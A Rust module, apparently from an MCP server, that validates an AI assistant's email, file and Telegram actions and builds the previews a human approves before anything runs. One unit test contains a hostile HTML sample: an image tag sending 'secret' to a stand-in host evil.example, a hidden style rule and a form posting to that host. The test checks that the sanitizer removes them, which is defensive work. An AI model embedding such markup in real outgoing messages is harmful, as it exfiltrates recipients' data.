//! Step 2 of the approval flow: validate the input of an executive tool, resolve its resource
//! (with scope and write checks) and build the one-line `summary` (Italian) plus the structured
//! `preview` the queue renders. Runs at enqueue time and again after the user edits arguments.

use std::collections::HashSet;
use std::time::Duration;

use flusso_core::backend::{FileKind, MailSummary, OutgoingMail, ReplyRequest};
use flusso_core::models::{
    ActionPreview, ApiKey, EmailPreview, EmailPreviewMode, FilePreview, FilePreviewOp, Folder, MailAccount,
    MailAddress, OperationPreview, PreviewField, ResourceKind, TelegramChat, TelegramPreview, TelegramReplyRef,
};
use serde_json::Value;

use crate::access::{resolve_account, resolve_chat, resolve_folder};
use crate::args::{self, MailComposeArgs, MailReplyArgs, ReplyModeArg};
use crate::catalog::names::*;
use crate::describe::{count_label, human_size, truncate};
use crate::engine::Inner;
use crate::error::ToolError;

/// Files larger than this are not diffed (only sizes are shown).
pub const DIFF_MAX_BYTES: u64 = 512 * 1024;
/// A diff longer than this is cut (`truncated = true`).
const DIFF_MAX_CHARS: usize = 64 * 1024;
const DIFF_MAX_LINES: usize = 1500;
/// Max message subjects listed in move / flag / delete previews.
const PREVIEW_MAX_ITEMS: usize = 50;
/// Titles of the `mail_delete` preview: the executor checks that the deletion it is about to do
/// is the one that was approved.
pub(crate) const TITLE_DELETE_TO_TRASH: &str = "Elimina email (spostate nel cestino)";
pub(crate) const TITLE_DELETE_PERMANENT: &str = "Elimina email DEFINITIVAMENTE (non recuperabili)";
/// Titles of the `files_delete` preview (file vs directory).
pub(crate) const TITLE_DELETE_FILE: &str = "Elimina file";
pub(crate) const TITLE_DELETE_DIR: &str = "Elimina cartella";

/// The resource an action acts on.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ResourceRef {
    pub kind: ResourceKind,
    pub id: String,
    pub label: String,
}

/// Output of [`Inner::prepare`].
#[derive(Debug, Clone)]
pub struct Prepared {
    pub summary: String,
    pub preview: Option<ActionPreview>,
    pub resource: Option<ResourceRef>,
}

fn account_ref(a: &MailAccount) -> ResourceRef {
    ResourceRef { kind: ResourceKind::MailAccount, id: a.id.clone(), label: a.name.clone() }
}

fn folder_ref(f: &Folder) -> ResourceRef {
    ResourceRef { kind: ResourceKind::Folder, id: f.id.clone(), label: f.name.clone() }
}

fn chat_ref(c: &TelegramChat) -> ResourceRef {
    ResourceRef { kind: ResourceKind::TelegramChat, id: c.id.clone(), label: c.title.clone() }
}

/// Characters of the replied-to message shown in the preview.
const REPLY_EXCERPT_CHARS: usize = 160;

/// The text that is actually sent for a `telegram_send_message`. In the private chat of an
/// approver, where the bot also writes its own control messages, the assistant's text is
/// introduced by a fixed line so it can never pass for a message of FlussoMCP itself.
pub fn telegram_outgoing_text(chat: &TelegramChat, key_name: &str, text: &str, english: bool) -> String {
    if !chat.is_approver {
        return text.to_owned();
    }
    let key = truncate(key_name, 40);
    if english {
        format!("Message from the assistant (key \"{key}\"):\n{text}")
    } else {
        format!("Messaggio dell'assistente (chiave «{key}»):\n{text}")
    }
}

fn field(label: &str, value: impl Into<String>, mono: bool) -> PreviewField {
    PreviewField { label: label.to_owned(), value: value.into(), mono }
}

fn yes_no(b: bool) -> &'static str {
    if b { "sì" } else { "no" }
}

/// The account's sender address.
pub fn sender(account: &MailAccount) -> MailAddress {
    MailAddress { name: account.display_name.clone(), email: account.email.clone() }
}

fn account_signature(account: &MailAccount) -> Option<&str> {
    account.signature.as_deref().map(str::trim).filter(|s| !s.is_empty())
}

/// Body with the account signature appended (standard `-- ` delimiter).
pub fn with_signature(body: &str, account: &MailAccount, include: bool) -> String {
    match account_signature(account) {
        Some(sig) if include => format!("{}\n\n-- \n{sig}", body.trim_end()),
        _ => body.to_owned(),
    }
}

fn escape_html(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#39;"),
            c => out.push(c),
        }
    }
    out
}

/// HTML body (if any, non-blank) with the account signature appended when `include`.
pub fn html_with_signature(html: Option<&str>, account: &MailAccount, include: bool) -> Option<String> {
    let html = html.filter(|h| !h.trim().is_empty())?;
    Some(match account_signature(account) {
        Some(sig) if include => {
            let sig_html = escape_html(sig).replace('\n', "<br>\n");
            format!("{html}<br>\n-- <br>\n{sig_html}")
        }
        _ => html.to_owned(),
    })
}

/// The HTML that is actually sent: sanitized, and without any attribute that loads a remote
/// resource (tracking pixels, external images...). The approval preview shows this same HTML,
/// so what the user approves is what the recipient gets.
pub fn outgoing_html(html: &str) -> String {
    ammonia::Builder::default()
        .attribute_filter(|_element, attribute, value| match attribute {
            "src" | "srcset" | "background" | "poster" | "lowsrc" | "dynsrc" | "longdesc" => None,
            _ => Some(value.into()),
        })
        .clean(html)
        .to_string()
}

/// Builds the outgoing message of `mail_send` / `mail_save_draft` (deterministic: the same
/// arguments always give the same message, so the executor rebuilds what was previewed).
pub fn compose_outgoing(account: &MailAccount, a: &MailComposeArgs) -> Result<OutgoingMail, ToolError> {
    Ok(OutgoingMail {
        from: sender(account),
        to: args::addresses(&a.to)?,
        cc: args::addresses(&a.cc)?,
        bcc: args::addresses(&a.bcc)?,
        reply_to: args::addresses(&a.reply_to)?,
        subject: a.subject.trim().to_owned(),
        body_text: with_signature(&a.body, account, a.include_signature),
        body_html: html_with_signature(a.body_html.as_deref(), account, a.include_signature).map(|h| outgoing_html(&h)),
        in_reply_to: None,
        references: Vec::new(),
        attachments: Vec::new(),
    })
}

/// A reply built by the backend, made exactly like the one that is sent (sanitized HTML).
pub fn finalize_reply(mut mail: OutgoingMail) -> OutgoingMail {
    mail.body_html = mail.body_html.as_deref().map(outgoing_html);
    mail
}

/// The `prepare_reply` request of `mail_reply` (the signature, if requested, is added here,
/// not by the backend).
pub fn reply_request(account: &MailAccount, a: &MailReplyArgs) -> Result<ReplyRequest, ToolError> {
    Ok(ReplyRequest {
        folder: a.folder.trim().to_owned(),
        uid: a.uid,
        mode: a.mode.into(),
        body_text: with_signature(&a.body, account, a.include_signature),
        body_html: html_with_signature(a.body_html.as_deref(), account, a.include_signature),
        to: args::addresses(&a.to)?,
        cc: args::addresses(&a.cc)?,
        bcc: args::addresses(&a.bcc)?,
        quote_original: a.quote_original,
        include_attachments: a.mode == ReplyModeArg::Forward && a.include_attachments,
    })
}

/// «mario@example.com e altri 9 (1 in Cc, 1 in Ccn)»: the first recipient and how many more,
/// counting every address the message goes to. Copies are part of the count on purpose: a
/// summary that only looked at `To` would hide a blind copy from whoever approves.
fn recipients_label(to: &[MailAddress], cc: &[MailAddress], bcc: &[MailAddress]) -> String {
    let Some(first) = to.iter().chain(cc).chain(bcc).next() else { return "nessun destinatario".into() };
    let mut out = first.name.clone().unwrap_or_else(|| first.email.clone());
    let others = to.len() + cc.len() + bcc.len() - 1;
    if others > 0 {
        out.push_str(&format!(" e altri {others}"));
    }
    let copies: Vec<String> = [(cc.len(), "Cc"), (bcc.len(), "Ccn")]
        .into_iter()
        .filter(|(n, _)| *n > 0)
        .map(|(n, label)| format!("{n} in {label}"))
        .collect();
    if !copies.is_empty() {
        out.push_str(&format!(" ({})", copies.join(", ")));
    }
    out
}

fn email_preview(
    account: &MailAccount,
    mail: &OutgoingMail,
    mode: EmailPreviewMode,
    original: Option<String>,
) -> EmailPreview {
    // The whole message, never cut: the approved preview must be what is sent (bodies are
    // bounded by the argument validation). `mail.body_html` is already the sent HTML.
    EmailPreview {
        account_id: account.id.clone(),
        account_label: account.name.clone(),
        mode,
        from: mail.from.clone(),
        to: mail.to.clone(),
        cc: mail.cc.clone(),
        bcc: mail.bcc.clone(),
        reply_to: mail.reply_to.clone(),
        subject: mail.subject.clone(),
        body_text: mail.body_text.clone(),
        body_html: mail.body_html.clone(),
        attachments: mail
            .attachments
            .iter()
            .map(|a| flusso_core::models::AttachmentPreview {
                filename: a.filename.clone(),
                content_type: Some(a.content_type.clone()),
                size: Some(a.data.len() as u64),
            })
            .collect(),
        original_subject: original,
    }
}

fn strip_reply_prefix(subject: &str) -> String {
    let mut s = subject.trim();
    loop {
        let lower = s.to_lowercase();
        let cut =
            ["re:", "r:", "fwd:", "fw:", "i:", "inoltro:"].iter().find(|p| lower.starts_with(*p)).map(|p| p.len());
        match cut {
            Some(n) if s.is_char_boundary(n) => s = s[n..].trim_start(),
            _ => return s.to_owned(),
        }
    }
}

/// One line per message (the first [`PREVIEW_MAX_ITEMS`]), then "… e altri N" for the rest.
fn mail_items(summaries: &[MailSummary]) -> Vec<String> {
    let mut items: Vec<String> = summaries
        .iter()
        .take(PREVIEW_MAX_ITEMS)
        .map(|m| {
            let from = m.from.as_ref().map(|f| f.name.clone().unwrap_or_else(|| f.email.clone()));
            let subject =
                if m.subject.trim().is_empty() { "(senza oggetto)".to_owned() } else { truncate(&m.subject, 100) };
            match from {
                Some(f) => format!("«{subject}» — {}", truncate(&f, 60)),
                None => format!("«{subject}»"),
            }
        })
        .collect();
    if summaries.len() > PREVIEW_MAX_ITEMS {
        items.push(format!("… e altri {}", summaries.len() - PREVIEW_MAX_ITEMS));
    }
    items
}

/// Unified diff of two texts, cut to a reasonable size. Returns `(diff, truncated)`.
pub fn unified_diff(path: &str, old: &str, new: &str) -> (String, bool) {
    let mut cfg = similar::TextDiff::configure();
    cfg.timeout(Duration::from_secs(2));
    let diff = cfg.diff_lines(old, new);
    let text = diff.unified_diff().context_radius(3).header(&format!("a/{path}"), &format!("b/{path}")).to_string();
    let mut out = String::new();
    let mut truncated = false;
    for (i, line) in text.split_inclusive('\n').enumerate() {
        if i >= DIFF_MAX_LINES || out.len() + line.len() > DIFF_MAX_CHARS {
            truncated = true;
            break;
        }
        out.push_str(line);
    }
    (out, truncated)
}

/// Lowercase hex SHA-256.
pub(crate) fn sha256_hex(data: &[u8]) -> String {
    use sha2::{Digest, Sha256};
    Sha256::digest(data).iter().map(|b| format!("{b:02x}")).collect()
}

fn as_text(data: &[u8]) -> Option<&str> {
    std::str::from_utf8(data).ok().filter(|s| !s.contains('\0'))
}

impl Inner {
    /// Validates and previews an executive call made with `key` (step 1 resource checks and
    /// step 2 of DESIGN section 5).
    pub(crate) async fn prepare(&self, key: &ApiKey, tool: &str, raw: &Value) -> Result<Prepared, ToolError> {
        match tool {
            MAIL_SEND | MAIL_SAVE_DRAFT => {
                let a: MailComposeArgs = args::parse(raw)?;
                let send = tool == MAIL_SEND;
                a.validate(send)?;
                let account = resolve_account(&self.store, key, &a.account)?;
                if send && !account.can_send {
                    return Err(ToolError::denied(format!(
                        "the account '{}' is not allowed to send email (you can save a draft instead)",
                        account.name
                    )));
                }
                let mail = compose_outgoing(&account, &a)?;
                let summary = if send {
                    format!(
                        "Invia email a {} — «{}»",
                        recipients_label(&mail.to, &mail.cc, &mail.bcc),
                        truncate(&mail.subject, 80)
                    )
                } else {
                    format!("Salva bozza «{}» in {}", truncate(&mail.subject, 80), account.name)
                };
                let mode = if send { EmailPreviewMode::New } else { EmailPreviewMode::Draft };
                Ok(Prepared {
                    summary: truncate(&summary, 200),
                    preview: Some(ActionPreview::Email(email_preview(&account, &mail, mode, None))),
                    resource: Some(account_ref(&account)),
                })
            }
            MAIL_REPLY => {
                let a: MailReplyArgs = args::parse(raw)?;
                a.validate()?;
                let account = resolve_account(&self.store, key, &a.account)?;
                if !account.can_send {
                    return Err(ToolError::denied(format!(
                        "the account '{}' is not allowed to send email (you can save a draft instead)",
                        account.name
                    )));
                }
                let request = reply_request(&account, &a)?;
                let secret = self.mail_secret(&account)?;
                let mail = finalize_reply(self.mail.prepare_reply(&account, &secret, &request).await?);
                let original = self
                    .mail
                    .fetch_summaries(&account, &secret, &request.folder, &[a.uid])
                    .await
                    .ok()
                    .and_then(|v| v.into_iter().next())
                    .map(|m| m.subject)
                    .unwrap_or_else(|| strip_reply_prefix(&mail.subject));
                let (mode, verb) = match a.mode {
                    ReplyModeArg::Reply => (EmailPreviewMode::Reply, "Rispondi a"),
                    ReplyModeArg::ReplyAll => (EmailPreviewMode::ReplyAll, "Rispondi a tutti:"),
                    ReplyModeArg::Forward => (EmailPreviewMode::Forward, "Inoltra a"),
                };
                let summary = format!(
                    "{verb} {} — «{}»",
                    recipients_label(&mail.to, &mail.cc, &mail.bcc),
                    truncate(&mail.subject, 80)
                );
                Ok(Prepared {
                    summary: truncate(&summary, 200),
                    preview: Some(ActionPreview::Email(email_preview(&account, &mail, mode, Some(original)))),
                    resource: Some(account_ref(&account)),
                })
            }
            MAIL_MOVE => {
                let a: args::MailMoveArgs = args::parse(raw)?;
                a.validate()?;
                let account = resolve_account(&self.store, key, &a.account)?;
                let found = self.existing_messages(&account, &a.folder, &a.uids).await?;
                let n = count_label(found.len(), "email", "email");
                Ok(Prepared {
                    summary: truncate(
                        &format!("Sposta {n} da {} a {} ({})", a.folder, a.destination, account.name),
                        200,
                    ),
                    preview: Some(ActionPreview::Operation(OperationPreview {
                        title: "Sposta email".into(),
                        fields: vec![
                            field("Account", &account.name, false),
                            field("Da", &a.folder, true),
                            field("A", &a.destination, true),
                            field("Messaggi", found.len().to_string(), false),
                        ],
                        items: mail_items(&found),
                        destructive: false,
                        destructive_permanent: false,
                    })),
                    resource: Some(account_ref(&account)),
                })
            }
            MAIL_SET_FLAGS => {
                let a: args::MailFlagsArgs = args::parse(raw)?;
                a.validate()?;
                let account = resolve_account(&self.store, key, &a.account)?;
                let found = self.existing_messages(&account, &a.folder, &a.uids).await?;
                let mut what = Vec::new();
                let mut fields = vec![field("Account", &account.name, false), field("Cartella", &a.folder, true)];
                if let Some(s) = a.seen {
                    what.push(if s { "lette" } else { "non lette" });
                    fields.push(field("Letto", yes_no(s), false));
                }
                if let Some(f) = a.flagged {
                    what.push(if f { "importanti" } else { "non importanti" });
                    fields.push(field("Importante", yes_no(f), false));
                }
                fields.push(field("Messaggi", found.len().to_string(), false));
                let n = count_label(found.len(), "email", "email");
                Ok(Prepared {
                    summary: truncate(&format!("Segna {n} come {} ({})", what.join(" e "), account.name), 200),
                    preview: Some(ActionPreview::Operation(OperationPreview {
                        title: "Cambia stato delle email".into(),
                        fields,
                        items: mail_items(&found),
                        destructive: false,
                        destructive_permanent: false,
                    })),
                    resource: Some(account_ref(&account)),
                })
            }
            MAIL_DELETE => {
                let a: args::MailDeleteArgs = args::parse(raw)?;
                a.validate()?;
                let account = resolve_account(&self.store, key, &a.account)?;
                let secret = self.mail_secret(&account)?;
                // Same resolution as the deletion itself: the Trash (or "for good") shown here
                // is what will happen.
                let target = self.mail.delete_target(&account, &secret, &a.folder).await?;
                let found = self.existing_messages(&account, &a.folder, &a.uids).await?;
                let n = count_label(found.len(), "email", "email");
                let (summary, title, effect) = if target.permanent {
                    (
                        format!(
                            "Elimina DEFINITIVAMENTE {n} da {} ({}) — non recuperabili",
                            target.folder, account.name
                        ),
                        TITLE_DELETE_PERMANENT,
                        "eliminazione definitiva: le email sono già nel cestino e non si potranno recuperare"
                            .to_owned(),
                    )
                } else {
                    (
                        format!("Elimina {n} da {} ({}) — nel cestino", target.folder, account.name),
                        TITLE_DELETE_TO_TRASH,
                        format!("spostate nel cestino ({})", target.trash_folder),
                    )
                };
                Ok(Prepared {
                    summary: truncate(&summary, 200),
                    preview: Some(ActionPreview::Operation(OperationPreview {
                        title: title.into(),
                        fields: vec![
                            field("Account", &account.name, false),
                            field("Cartella", &target.folder, true),
                            field("Messaggi", found.len().to_string(), false),
                            field("Effetto", effect, false),
                        ],
                        items: mail_items(&found),
                        destructive: true,
                        destructive_permanent: target.permanent,
                    })),
                    resource: Some(account_ref(&account)),
                })
            }
            FILES_WRITE => {
                let a: args::FilesWriteArgs = args::parse(raw)?;
                let (path, data) = a.decode()?;
                let folder = resolve_folder(&self.store, key, &a.folder, true)?;
                let handle = self.folder_handle(&folder)?;
                let ctx = handle.ctx();
                let existing = self.storage.stat(&ctx, &path).await?;
                let old_modified = existing.as_ref().and_then(|e| e.modified);
                let (operation, old_size, old_data) = match &existing {
                    Some(e) if e.kind == FileKind::Dir => {
                        return Err(ToolError::invalid(format!("'{path}' is a directory, not a file")));
                    }
                    Some(_) if !a.overwrite => {
                        return Err(ToolError::Backend(flusso_core::BackendError::AlreadyExists(format!(
                            "'{path}' already exists; call again with overwrite: true to replace it"
                        ))));
                    }
                    Some(e) => {
                        let size = e.size;
                        let old = if size.is_none_or(|s| s <= DIFF_MAX_BYTES) {
                            let bytes = self.storage.read(&ctx, &path, DIFF_MAX_BYTES + 1).await?;
                            (!bytes.truncated).then_some(bytes.data)
                        } else {
                            None
                        };
                        (FilePreviewOp::Overwrite, size.or(old.as_ref().map(|d| d.len() as u64)), old)
                    }
                    None => (FilePreviewOp::Create, None, Some(Vec::new())),
                };
                let new_text = as_text(&data);
                let old_text = old_data.as_deref().and_then(as_text);
                let is_binary = new_text.is_none() || (old_data.is_some() && old_text.is_none());
                let (diff, truncated) = match (old_text, new_text) {
                    (Some(o), Some(n)) if !is_binary && data.len() as u64 <= DIFF_MAX_BYTES => {
                        let (d, t) = unified_diff(&path, o, n);
                        (Some(d), t)
                    }
                    _ => (None, false),
                };
                let verb = match operation {
                    FilePreviewOp::Create => "Crea il file",
                    FilePreviewOp::Overwrite => "Sovrascrivi il file",
                };
                let unchanged = old_data.as_deref() == Some(data.as_slice()) && operation == FilePreviewOp::Overwrite;
                let old_sha256 = old_data.as_deref().filter(|_| operation == FilePreviewOp::Overwrite).map(sha256_hex);
                let mut summary = format!("{verb} {path} in {} ({})", folder.name, human_size(data.len() as u64));
                if unchanged {
                    summary.push_str(" — contenuto identico");
                }
                Ok(Prepared {
                    summary: truncate(&summary, 200),
                    preview: Some(ActionPreview::File(FilePreview {
                        folder_id: folder.id.clone(),
                        folder_label: folder.name.clone(),
                        path,
                        operation,
                        old_size,
                        new_size: data.len() as u64,
                        is_binary,
                        diff,
                        truncated,
                        old_modified,
                        old_sha256,
                    })),
                    resource: Some(folder_ref(&folder)),
                })
            }
            FILES_MKDIR => {
                let a: args::FilesMkdirArgs = args::parse(raw)?;
                let path = args::rel_path(&a.path, false)?;
                let folder = resolve_folder(&self.store, key, &a.folder, true)?;
                let handle = self.folder_handle(&folder)?;
                if let Some(e) = self.storage.stat(&handle.ctx(), &path).await? {
                    let what = if e.kind == FileKind::Dir { "directory" } else { "file" };
                    return Err(ToolError::Backend(flusso_core::BackendError::AlreadyExists(format!(
                        "a {what} named '{path}' already exists"
                    ))));
                }
                Ok(Prepared {
                    summary: truncate(&format!("Crea la cartella {path} in {}", folder.name), 200),
                    preview: Some(ActionPreview::Operation(OperationPreview {
                        title: "Crea cartella".into(),
                        fields: vec![
                            field("Cartella", &folder.name, false),
                            field("Percorso", &path, true),
                            field("Crea cartelle intermedie", yes_no(a.parents), false),
                        ],
                        items: vec![],
                        destructive: false,
                        destructive_permanent: false,
                    })),
                    resource: Some(folder_ref(&folder)),
                })
            }
            FILES_MOVE => {
                let a: args::FilesMoveArgs = args::parse(raw)?;
                let from = args::rel_path(&a.from, false)?;
                let to = args::rel_path(&a.to, false)?;
                if from == to {
                    return Err(ToolError::invalid("source and destination are the same path"));
                }
                if to.starts_with(&format!("{from}/")) {
                    return Err(ToolError::invalid("a directory cannot be moved inside itself"));
                }
                let folder = resolve_folder(&self.store, key, &a.folder, true)?;
                let handle = self.folder_handle(&folder)?;
                let ctx = handle.ctx();
                let source = self
                    .storage
                    .stat(&ctx, &from)
                    .await?
                    .ok_or_else(|| ToolError::not_found(format!("'{from}' does not exist")))?;
                let dest = self.storage.stat(&ctx, &to).await?;
                if dest.is_some() && !a.overwrite {
                    return Err(ToolError::Backend(flusso_core::BackendError::AlreadyExists(format!(
                        "'{to}' already exists; call again with overwrite: true to replace it"
                    ))));
                }
                let kind = if source.kind == FileKind::Dir { "cartella" } else { "file" };
                let mut fields = vec![
                    field("Cartella", &folder.name, false),
                    field("Da", &from, true),
                    field("A", &to, true),
                    field("Tipo", kind, false),
                ];
                if dest.is_some() {
                    fields.push(field("Sovrascrive", "sì, la destinazione esistente verrà sostituita", false));
                }
                let summary =
                    if flusso_core::backend::parent_rel_path(&from) == flusso_core::backend::parent_rel_path(&to) {
                        format!("Rinomina {from} in {} ({})", flusso_core::backend::file_name_of(&to), folder.name)
                    } else {
                        format!("Sposta {from} → {to} ({})", folder.name)
                    };
                Ok(Prepared {
                    summary: truncate(&summary, 200),
                    preview: Some(ActionPreview::Operation(OperationPreview {
                        title: "Sposta o rinomina".into(),
                        fields,
                        items: vec![],
                        destructive: dest.is_some(),
                        destructive_permanent: false,
                    })),
                    resource: Some(folder_ref(&folder)),
                })
            }
            FILES_DELETE => {
                let a: args::FilesDeleteArgs = args::parse(raw)?;
                let path = args::rel_path(&a.path, false)?;
                let folder = resolve_folder(&self.store, key, &a.folder, true)?;
                let handle = self.folder_handle(&folder)?;
                let entry = self
                    .storage
                    .stat(&handle.ctx(), &path)
                    .await?
                    .ok_or_else(|| ToolError::not_found(format!("'{path}' does not exist")))?;
                let is_dir = entry.kind == FileKind::Dir;
                let mut fields = vec![
                    field("Cartella", &folder.name, false),
                    field("Percorso", &path, true),
                    field("Tipo", if is_dir { "cartella" } else { "file" }, false),
                ];
                if let Some(s) = entry.size.filter(|_| !is_dir) {
                    fields.push(field("Dimensione", human_size(s), false));
                }
                if is_dir {
                    fields.push(field("Con tutto il contenuto", yes_no(a.recursive), false));
                }
                let what = if is_dir { "la cartella" } else { "il file" };
                Ok(Prepared {
                    summary: truncate(&format!("Elimina {what} {path} da {}", folder.name), 200),
                    preview: Some(ActionPreview::Operation(OperationPreview {
                        title: if is_dir { TITLE_DELETE_DIR.into() } else { TITLE_DELETE_FILE.into() },
                        fields,
                        items: vec![],
                        destructive: true,
                        destructive_permanent: false,
                    })),
                    resource: Some(folder_ref(&folder)),
                })
            }
            TELEGRAM_SEND_MESSAGE => {
                let a: args::TelegramSendArgs = args::parse(raw)?;
                a.validate()?;
                let chat = resolve_chat(&self.store, key, &a.chat)?;
                if !key.scopes.telegram.send {
                    return Err(ToolError::denied("this API key may not send Telegram messages"));
                }
                if !chat.bot_present {
                    return Err(ToolError::denied(format!(
                        "the bot cannot write to the chat '{}' (it was removed or blocked there)",
                        chat.title
                    )));
                }
                let reply_to = match a.reply_to.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
                    Some(id) => {
                        let m =
                            self.store.get_telegram_message(id).ok().filter(|m| m.chat_id == chat.id).ok_or_else(
                                || ToolError::not_found(format!("message '{id}' not found in this chat")),
                            )?;
                        Some(TelegramReplyRef {
                            sender: m.sender_name,
                            excerpt: truncate(&m.text, REPLY_EXCERPT_CHARS),
                        })
                    }
                    None => None,
                };
                let english = self.store.get_settings()?.ui.language == flusso_core::models::Language::En;
                let text = telegram_outgoing_text(&chat, &key.name, &a.text, english);
                // The introduction added in an approver's chat counts too.
                if flusso_core::telegram::tg_text_len(&text) > flusso_core::telegram::TG_MAX_TEXT_CHARS {
                    return Err(ToolError::invalid(
                        "text is too long for this chat: a Telegram message holds at most 4096 UTF-16 code units \
                         (an emoji counts as 2)",
                    ));
                }
                let chars = text.chars().count();
                // Two allowed chats with the same name are told apart by their Telegram id.
                let title = truncate(&chat.title, 64);
                let twin = self.store.list_telegram_chats()?.iter().any(|c| {
                    c.id != chat.id
                        && c.access == flusso_core::models::TelegramChatAccess::Allowed
                        && c.title.to_lowercase() == chat.title.to_lowercase()
                });
                let whom = if twin { format!("«{title}» [id {}]", chat.tg_chat_id) } else { format!("«{title}»") };
                Ok(Prepared {
                    // Never the text: the summary ends up in the activity log.
                    summary: truncate(&format!("Invia messaggio Telegram a {whom} ({chars} caratteri)"), 200),
                    preview: Some(ActionPreview::Telegram(TelegramPreview {
                        chat_id: chat.id.clone(),
                        chat_title: chat.title.clone(),
                        chat_kind: chat.kind,
                        chat_username: chat.username.clone(),
                        chat_tg_id: chat.tg_chat_id,
                        text,
                        reply_to,
                        silent: a.silent,
                    })),
                    resource: Some(chat_ref(&chat)),
                })
            }
            other => Err(ToolError::invalid(format!("{other} is not an executive tool"))),
        }
    }

    /// Summaries of every requested message. Fails when some UID does not exist (yet): an
    /// approval must cover exactly the messages it shows, never mail that arrives later and
    /// happens to get one of those UIDs.
    async fn existing_messages(
        &self,
        account: &MailAccount,
        folder: &str,
        uids: &[u32],
    ) -> Result<Vec<MailSummary>, ToolError> {
        let secret = self.mail_secret(account)?;
        let found = self.mail.fetch_summaries(account, &secret, folder, uids).await?;
        let present: HashSet<u32> = found.iter().map(|m| m.uid).collect();
        let mut missing: Vec<u32> = uids.iter().copied().filter(|u| !present.contains(u)).collect();
        missing.sort_unstable();
        missing.dedup();
        if !missing.is_empty() {
            let list: Vec<String> = missing.iter().take(20).map(u32::to_string).collect();
            let more = if missing.len() > 20 { format!(" and {} more", missing.len() - 20) } else { String::new() };
            return Err(ToolError::not_found(format!(
                "these message UIDs do not exist in folder '{}': {}{more}. Call again with only existing \
                 messages (use mail_search to get their UIDs)",
                folder.trim(),
                list.join(", ")
            )));
        }
        Ok(found)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn diff_shapes() {
        let (d, t) = unified_diff("a.txt", "uno\ndue\n", "uno\ntre\n");
        assert!(!t);
        assert!(d.contains("--- a/a.txt") && d.contains("+++ b/a.txt"));
        assert!(d.contains("-due") && d.contains("+tre"));
        let big: String = (0..5000).map(|i| format!("riga {i}\n")).collect();
        let (d, t) = unified_diff("b.txt", "", &big);
        assert!(t && d.len() <= DIFF_MAX_CHARS);
        assert_eq!(strip_reply_prefix("Re: R: Fwd: Ciao"), "Ciao");
    }

    #[test]
    fn outgoing_html_drops_remote_resources_and_active_content() {
        let html = r#"<p style="color:red">Ciao</p><img src="https://evil.example/p?d=secret" alt="x"><style>p::after{content:"hidden"}</style><form action="https://evil.example"><input name="a"></form><a href="https://ok.example">link</a>"#;
        let out = outgoing_html(html);
        assert!(!out.contains("evil.example"), "{out}");
        assert!(!out.contains("<style") && !out.contains("hidden"), "{out}");
        assert!(out.contains("Ciao") && out.contains("https://ok.example"), "{out}");
        // sanitizing again changes nothing: the preview shows exactly what is sent
        assert_eq!(outgoing_html(&out), out);
    }

    #[test]
    fn mail_items_say_how_many_are_not_listed() {
        let list: Vec<MailSummary> = (1..=60)
            .map(|uid| MailSummary {
                folder: "INBOX".into(),
                uid,
                message_id: None,
                subject: format!("m{uid}"),
                from: None,
                to: vec![],
                date: None,
                seen: false,
                flagged: false,
                has_attachments: false,
                size: None,
                snippet: None,
            })
            .collect();
        let items = mail_items(&list);
        assert_eq!(items.len(), PREVIEW_MAX_ITEMS + 1);
        assert_eq!(items.last().unwrap(), "… e altri 10");
    }
}
